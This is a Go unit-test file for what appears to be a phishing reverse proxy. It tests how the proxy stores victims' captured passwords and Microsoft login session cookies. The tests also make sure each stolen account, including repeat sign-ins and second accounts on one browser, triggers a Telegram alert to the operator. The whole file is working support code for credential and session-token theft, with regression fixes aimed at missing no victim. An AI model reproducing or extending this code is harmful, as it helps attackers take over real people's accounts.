package proxy

import (
	"testing"
	"time"
)

// One capture is one alert. The completion marker lands on the auth host and
// then again from the app bootstrap, so MarkComplete gets called repeatedly for
// the same session.
func TestRepeatedCompletionAlertsOnce(t *testing.T) {
	ds := NewDataStore("", nil)
	ds.UpsertCredential("v1", "a@example.com", "pw", nil, "", "", "", "ph")

	v := ds.victims["v1"]
	ds.MarkComplete(v)
	if v.ReportedEpoch != v.Epoch+1 {
		t.Fatalf("ReportedEpoch = %d, want %d", v.ReportedEpoch, v.Epoch+1)
	}
	if got := ds.gen["v1"]; got != 1 {
		t.Fatalf("gen = %d, want 1", got)
	}

	ds.MarkComplete(v)
	ds.MarkComplete(v)
	if got := ds.gen["v1"]; got != 1 {
		t.Fatalf("gen = %d after repeats, want 1", got)
	}
}

// A different account signing in on the same browser is a second capture and
// has to alert. Regression: the persisted ReportedEpoch used to survive the
// identity change and swallow the second account silently.
func TestSecondIdentityOnSameVictimAlertsAgain(t *testing.T) {
	ds := NewDataStore("", nil)
	ds.UpsertCredential("v1", "first@example.com", "pw1", nil, "", "", "", "ph")

	v := ds.victims["v1"]
	ds.MarkComplete(v)
	if got := ds.gen["v1"]; got != 1 {
		t.Fatalf("first capture gen = %d, want 1", got)
	}

	ds.UpsertCredential("v1", "second@example.com", "pw2", nil, "", "", "", "ph")

	if v.Username != "second@example.com" {
		t.Fatalf("username = %q, want second@example.com", v.Username)
	}
	if v.Epoch != 1 {
		t.Fatalf("epoch = %d after identity change, want 1", v.Epoch)
	}
	if v.ReportedEpoch != 0 {
		t.Fatalf("ReportedEpoch = %d after identity change, want 0", v.ReportedEpoch)
	}

	ds.MarkComplete(v)
	if got := ds.gen["v1"]; got != 2 {
		t.Fatalf("second capture gen = %d, want 2", got)
	}
}

// Same account, same record: the epoch does not move and nothing re-alerts.
func TestSameIdentityDoesNotBumpEpoch(t *testing.T) {
	ds := NewDataStore("", nil)
	ds.UpsertCredential("v1", "a@example.com", "pw", nil, "", "", "", "ph")
	ds.UpsertCredential("v1", "a@example.com", "pw", nil, "", "", "", "ph")

	if v := ds.victims["v1"]; v.Epoch != 0 {
		t.Fatalf("epoch = %d, want 0", v.Epoch)
	}
}

// The same account signing in again after its capture was already reported is
// a fresh capture and must alert again. Regression: the old ReportedEpoch
// swallowed the second sign-in silently.
func TestSameIdentitySecondSignInAlertsAgain(t *testing.T) {
	ds := NewDataStore("", nil)
	ds.UpsertCredential("v1", "a@example.com", "pw1", nil, "", "", "", "ph")
	v := ds.victims["v1"]
	ds.MarkComplete(v)
	if got := ds.gen["v1"]; got != 1 {
		t.Fatalf("first capture gen = %d, want 1", got)
	}

	// A fresh password POST for the same account.
	ds.UpsertCredential("v1", "a@example.com", "pw2", nil, "", "", "", "ph")
	if v.Epoch != 1 {
		t.Fatalf("epoch = %d after re-sign-in, want 1", v.Epoch)
	}
	if v.ReportedEpoch != 0 {
		t.Fatalf("ReportedEpoch = %d after re-sign-in, want 0", v.ReportedEpoch)
	}
	ds.MarkComplete(v)
	if got := ds.gen["v1"]; got != 2 {
		t.Fatalf("second capture gen = %d, want 2", got)
	}

	// The username-only POST that precedes the password must not bump again.
	ds.UpsertCredential("v1", "a@example.com", "", nil, "", "", "", "ph")
	if v.Epoch != 1 {
		t.Fatalf("username-only POST bumped epoch to %d", v.Epoch)
	}
}

// A visitor who only produced cookies (anonymous record) completes and reports.
// The real sign-in that follows on the same browser is a fresh capture and must
// alert too. Regression: the anonymous record's ReportedEpoch swallowed it and
// the operator never got the Telegram alert for the named account.
func TestAnonymousCookiesThenSignInAlerts(t *testing.T) {
	ds := NewDataStore("", nil)
	ds.UpsertSession("v1", "login.microsoftonline.com", "ESTSAUTHPERSISTENT", "tok", "", "ph", time.Time{})

	v := ds.victims["v1"]
	ds.MarkComplete(v)
	if got := ds.gen["v1"]; got != 1 {
		t.Fatalf("anonymous capture gen = %d, want 1", got)
	}

	ds.UpsertCredential("v1", "joshua@example.com", "pw", nil, "", "", "", "ph")
	if v.Epoch != 1 {
		t.Fatalf("epoch = %d after sign-in on anonymous record, want 1", v.Epoch)
	}
	if v.ReportedEpoch != 0 {
		t.Fatalf("ReportedEpoch = %d after sign-in, want 0", v.ReportedEpoch)
	}
	ds.MarkComplete(v)
	if got := ds.gen["v1"]; got != 2 {
		t.Fatalf("named capture gen = %d, want 2", got)
	}
}
